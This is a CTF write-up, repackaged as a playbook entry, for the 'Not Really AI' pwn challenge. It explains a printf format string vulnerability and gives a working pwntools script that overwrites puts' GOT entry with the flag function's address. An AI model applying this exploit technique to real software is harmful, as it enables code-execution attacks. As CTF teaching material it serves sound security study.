# Not Really AI

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D37F34829A360AB6`
> Repository: apoirrier/CTFs-writeups
> Original path: AwesomeCTF2020/PWN/NRA.md
> Source: https://github.com/apoirrier/CTFs-writeups/blob/ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc/AwesomeCTF2020/PWN/NRA.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** AwesomeCTF 2020
**Difficulty:** 

## Description

Let's decompile the binary with Ghidra. The main function calls the following function: There also is a function flaggy which discloses the flag. We can enter a string in a buffer, which is not vulnerable to buffer overflow, but then its content is printed using printf: this is a format string vulnerability.

## Concept

Reproduce the documented solution for Not Really AI and recover the flag.

## Objective

Reproduce the documented solution for Not Really AI and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 1/1 snippets parsed; none executed.

## Indicators

- Solution

## Tools

python, pwntools, checksec, ghidra

## Phases

### exploitation: Solution

Using checksec on the binary, we see that PIE is not enabled. Therefore we overwrite the GOT entry of puts with the address of flaggy. Flag:

```python
from pwn import *

sh = remote('{target_ip}', 34015)

puts_plt = 0x804c018
# flaggy = 0x08049245

print(sh.recvuntil("RACTF?").decode())

offset = 4
payload = p32(puts_plt) + p32(puts_plt + 2) + "%{}p%{}$hn%{}p%{}$hn\x00".format(0x804-8, offset+1, 0x9245-0x804, offset).encode()

sh.sendline(payload)

sh.interactive()
```

**Expected:** we see that PIE is not enabled.

## Source

- Repository: `apoirrier/CTFs-writeups`
- Path: `AwesomeCTF2020/PWN/NRA.md`
- Commit: `ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc`
- URL: https://github.com/apoirrier/CTFs-writeups/blob/ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc/AwesomeCTF2020/PWN/NRA.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
